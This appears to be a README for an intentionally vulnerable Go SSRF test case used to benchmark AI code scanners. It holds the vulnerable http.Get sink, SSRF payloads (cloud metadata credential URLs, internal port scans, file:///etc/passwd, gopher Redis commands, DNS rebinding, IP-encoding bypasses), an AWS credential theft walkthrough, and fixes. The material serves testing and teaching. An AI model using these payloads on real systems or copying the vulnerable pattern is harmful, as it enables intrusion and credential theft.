# Golang SSRF测试用例 01 - 无防护版本

## 📋 用例概述

**漏洞类型**: 服务端请求伪造 (SSRF - Server-Side Request Forgery)
**防护状态**: ❌ 无防护
**业务场景**: 内容爬虫服务
**Sink点**: `http.Get()` - HTTP请求
**危险等级**: 🔴 高危（内网访问、数据泄露）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到SSRF漏洞
2. ✅ 识别 `http.Get()` / `http.DefaultClient.Do()` 为SSRF的Sink点
3. ✅ 追踪从HTTP请求参数到网络请求的数据流
4. ✅ 理解SSRF的风险（内网扫描、云元数据访问）

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/crawler_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求，提取 url 参数
internal/service/crawler_service.go (服务层 - 传播过程)
    ↓ 内容处理，无任何URL验证
internal/util/fetcher.go (工具层 - Sink点)
    ↓ http.Get() 直接发起请求 [SINK]
internal/model/request.go (数据模型)
```

## 🔍 漏洞详情

### 核心漏洞

在 `internal/util/fetcher.go` 中直接使用用户输入的URL发起HTTP请求：

```go
// VULNERABLE CODE - 无任何URL验证
func FetchURL(url string) (string, error) {
    resp, err := http.Get(url)  // ⭐ Sink点：直接请求用户提供的URL
    if err != nil {
        return "", err
    }
    defer resp.Body.Close()

    body, err := ioutil.ReadAll(resp.Body)
    return string(body), err
}
```

### 漏洞特征

- ❌ 无URL格式验证
- ❌ 无协议白名单（http/https/file/gopher等）
- ❌ 无IP地址过滤（允许访问内网IP）
- ❌ 无域名白名单
- ❌ 无端口限制
- ❌ 无请求超时限制

## 📍 注入点列表

### 1. 爬取内容接口
**端点**: `POST /api/crawler/fetch`
**参数**: JSON body `{"url": "..."}`
**数据流**:
```
FetchContent() → FetchContent() → FetchURL() → http.Get()
```

### 2. 快速爬取接口
**端点**: `GET /api/crawler/quick`
**参数**: `url` (query参数)
**数据流**:
```
QuickFetch() → QuickFetch() → FetchURL() → http.Get()
```

### 3. 批量爬取接口
**端点**: `POST /api/crawler/batch`
**参数**: JSON body `{"urls": ["url1", "url2", ...]}`
**数据流**:
```
BatchFetch() → BatchFetch() → FetchURL() (多次调用) → http.Get()
```

## 🧪 测试用例

### Payload 1: 内网IP访问
```bash
# 访问内网服务器
POST /api/crawler/fetch
{
  "url": "http://192.168.1.1/admin"
}

# 访问本地服务
GET /api/crawler/quick?url=http://127.0.0.1:8080/admin
```

### Payload 2: 云元数据服务
```bash
# AWS EC2 元数据
POST /api/crawler/fetch
{
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}

# Google Cloud 元数据
{
  "url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
}

# Azure 元数据
{
  "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
}
```

### Payload 3: 内网端口扫描
```bash
# 扫描内网端口
POST /api/crawler/batch
{
  "urls": [
    "http://192.168.1.1:22",
    "http://192.168.1.1:80",
    "http://192.168.1.1:443",
    "http://192.168.1.1:3306",
    "http://192.168.1.1:6379",
    "http://192.168.1.1:27017"
  ]
}

# 通过响应时间判断端口是否开放
```

### Payload 4: 本地文件读取
```bash
# 使用 file:// 协议（如果支持）
POST /api/crawler/fetch
{
  "url": "file:///etc/passwd"
}

# 某些HTTP库可能支持
{
  "url": "file:///c:/windows/system.ini"
}
```

### Payload 5: 其他协议利用
```bash
# Gopher 协议（高级利用）
POST /api/crawler/fetch
{
  "url": "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a..."
}

# Dict 协议
{
  "url": "dict://127.0.0.1:11211/stat"
}

# FTP 协议
{
  "url": "ftp://192.168.1.1/"
}
```

### Payload 6: DNS重绑定攻击
```bash
# 使用DNS重绑定绕过IP检查
POST /api/crawler/fetch
{
  "url": "http://attacker-controlled-domain.com/"
}

# DNS首次解析返回公网IP（通过检查）
# DNS二次解析返回内网IP（实际请求）
```

### Payload 7: IPv6本地地址
```bash
# IPv6 localhost
POST /api/crawler/fetch
{
  "url": "http://[::1]/admin"
}

# IPv6 link-local
{
  "url": "http://[fe80::1]/internal"
}
```

### Payload 8: IP地址变体
```bash
# 十进制IP
POST /api/crawler/fetch
{
  "url": "http://2130706433/"  # 127.0.0.1
}

# 十六进制IP
{
  "url": "http://0x7f000001/"  # 127.0.0.1
}

# 八进制IP
{
  "url": "http://0177.0.0.1/"  # 127.0.0.1
}

# 短格式IP
{
  "url": "http://127.1/"  # 127.0.0.1
}
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 内网扫描 | 🔴 严重 | 可扫描内网端口和服务 |
| 数据泄露 | 🔴 严重 | 可读取内网服务数据 |
| 云凭证泄露 | 🔴🔴 极严重 | 可获取云服务访问凭证 |
| 本地文件读取 | 🟠 高 | 可能读取本地文件 |
| 服务探测 | 🔴 严重 | 可探测内网服务指纹 |

## 🎯 攻击场景示例

### 场景 1: 窃取AWS凭证
```bash
# 1. 获取角色名
POST /api/crawler/fetch
{
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}
# 响应: "web-server-role"

# 2. 获取临时凭证
{
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/web-server-role"
}
# 响应包含: AccessKeyId, SecretAccessKey, Token

# 3. 使用凭证访问AWS服务
```

### 场景 2: 内网Redis未授权访问
```bash
# 使用Gopher协议操作Redis
POST /api/crawler/fetch
{
  "url": "gopher://192.168.1.100:6379/_*1%0d%0a$4%0d%0aKEYS%0d%0a$1%0d%0a*%0d%0a"
}
# 可以执行Redis命令：获取所有key、写入webshell等
```

### 场景 3: 内网服务探测
```bash
# 探测内网Web服务
POST /api/crawler/batch
{
  "urls": [
    "http://192.168.1.10:8080",  # Jenkins
    "http://192.168.1.11:9000",  # SonarQube
    "http://192.168.1.12:5601",  # Kibana
    "http://192.168.1.13:8500",  # Consul
    "http://192.168.1.14:8080"   # Tomcat
  ]
}
# 根据响应内容和状态码识别服务类型
```

### 场景 4: 攻击内网应用
```bash
# 假设内网有未授权的管理接口
POST /api/crawler/fetch
{
  "url": "http://192.168.1.100:8080/admin/deleteUser?id=1"
}
# 可以通过SSRF执行内网管理操作
```

## 🛡️ 修复建议

### ❌ 错误做法（当前代码）
```go
// 直接使用用户输入的URL - 危险！
func FetchURL(url string) (string, error) {
    resp, err := http.Get(url)
    if err != nil {
        return "", err
    }
    defer resp.Body.Close()
    body, err := ioutil.ReadAll(resp.Body)
    return string(body), err
}
```

### ✅ 正确做法 1: 协议和域名白名单
```go
import (
    "net/url"
    "errors"
)

func FetchURL(urlString string) (string, error) {
    // 1. 解析URL
    parsedURL, err := url.Parse(urlString)
    if err != nil {
        return "", errors.New("invalid URL format")
    }

    // 2. 协议白名单
    if parsedURL.Scheme != "http" && parsedURL.Scheme != "https" {
        return "", errors.New("only http/https protocols allowed")
    }

    // 3. 域名白名单
    allowedDomains := []string{
        "api.example.com",
        "cdn.example.com",
    }

    if !contains(allowedDomains, parsedURL.Hostname()) {
        return "", errors.New("domain not in whitelist")
    }

    // 4. 发起请求
    resp, err := http.Get(urlString)
    // ...
}
```

### ✅ 正确做法 2: IP地址过滤
```go
import (
    "net"
    "errors"
)

func isPrivateIP(ip net.IP) bool {
    // 检查是否为私有IP
    return ip.IsLoopback() ||
           ip.IsPrivate() ||
           ip.IsLinkLocalUnicast() ||
           ip.IsLinkLocalMulticast()
}

func FetchURL(urlString string) (string, error) {
    parsedURL, _ := url.Parse(urlString)

    // 解析主机名为IP
    host := parsedURL.Hostname()
    ips, err := net.LookupIP(host)
    if err != nil {
        return "", err
    }

    // 检查所有解析的IP
    for _, ip := range ips {
        if isPrivateIP(ip) {
            return "", errors.New("private IP not allowed")
        }

        // 检查特殊IP段
        if ip.String() == "169.254.169.254" {  // AWS/Azure元数据
            return "", errors.New("metadata service not allowed")
        }
    }

    resp, err := http.Get(urlString)
    // ...
}
```

### ✅ 正确做法 3: 使用自定义HTTP客户端
```go
import (
    "net"
    "net/http"
    "time"
)

func createSafeClient() *http.Client {
    dialer := &net.Dialer{
        Timeout:   5 * time.Second,
        KeepAlive: 5 * time.Second,
    }

    transport := &http.Transport{
        DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
            // 自定义拨号逻辑，可以在连接前再次验证IP
            host, _, _ := net.SplitHostPort(addr)
            ip := net.ParseIP(host)

            if ip != nil && isPrivateIP(ip) {
                return nil, errors.New("private IP blocked")
            }

            return dialer.DialContext(ctx, network, addr)
        },
        DisableKeepAlives:   true,
        MaxIdleConns:        10,
        IdleConnTimeout:     30 * time.Second,
        TLSHandshakeTimeout: 5 * time.Second,
    }

    return &http.Client{
        Transport: transport,
        Timeout:   10 * time.Second,
        CheckRedirect: func(req *http.Request, via []*http.Request) error {
            // 限制重定向次数
            if len(via) >= 3 {
                return errors.New("too many redirects")
            }

            // 验证重定向目标
            if isPrivateIP(net.ParseIP(req.URL.Hostname())) {
                return errors.New("redirect to private IP blocked")
            }

            return nil
        },
    }
}
```

### ✅ 正确做法 4: DNS重绑定防护
```go
func FetchURL(urlString string) (string, error) {
    parsedURL, _ := url.Parse(urlString)
    host := parsedURL.Hostname()

    // 第一次DNS解析
    ips1, _ := net.LookupIP(host)
    for _, ip := range ips1 {
        if isPrivateIP(ip) {
            return "", errors.New("private IP detected")
        }
    }

    // 建立连接时再次验证（防止DNS重绑定）
    client := createSafeClient()  // 使用上面的安全客户端
    resp, err := client.Get(urlString)
    // ...
}
```

## 📁 文件清单

```
golang-ssrf-01/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── crawler_controller.go   # handler层，接收HTTP请求
    ├── service/
    │   └── crawler_service.go      # 服务层，内容处理
    ├── util/
    │   └── fetcher.go              # ⭐ 工具层，http.Get()请求 [SINK点]
    └── model/
        └── request.go              # 请求数据模型
```

## 🚀 运行方式

### 1. 安装依赖
```bash
cd golang-ssrf-01
go mod init ssrf01
go mod tidy
```

### 2. 启动服务
```bash
go run main.go
```

服务将在 `http://localhost:8080` 启动

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ❌ 切勿在生产环境使用
> - ❌ 代码故意包含SSRF漏洞
> - ⚠️ 可能被用于攻击内网服务
> - ⚠️ 可能导致云凭证泄露
> - ✅ 仅用于测试AI代码扫描工具的检测能力
> - ✅ 建议在隔离的测试环境中运行

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 检测到SSRF漏洞
   - ✅ 标记为高危风险

2. **Sink点识别** (必须)
   - ✅ 识别 `http.Get()` 为SSRF的Sink点
   - ✅ 识别 `http.Client.Do()` 为SSRF的Sink点
   - ✅ 识别其他HTTP请求方法

3. **数据流分析** (必须)
   - ✅ 追踪从HTTP参数到网络请求的完整数据流
   - ✅ 识别所有3个注入点

4. **风险说明** (推荐)
   - ✅ 说明可能访问内网资源
   - ✅ 提及云元数据服务风险
   - ✅ 提供修复建议

## 📚 相关资料

- [OWASP SSRF](https://owasp.org/www-community/attacks/Server_Side_Request_Forgery)
- [Go HTTP客户端安全](https://golang.org/pkg/net/http/)
- [云元数据服务安全](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html)

## 🔗 相关测试用例

- **golang-ssrf-02**: SSRF有防护但可绕过版本
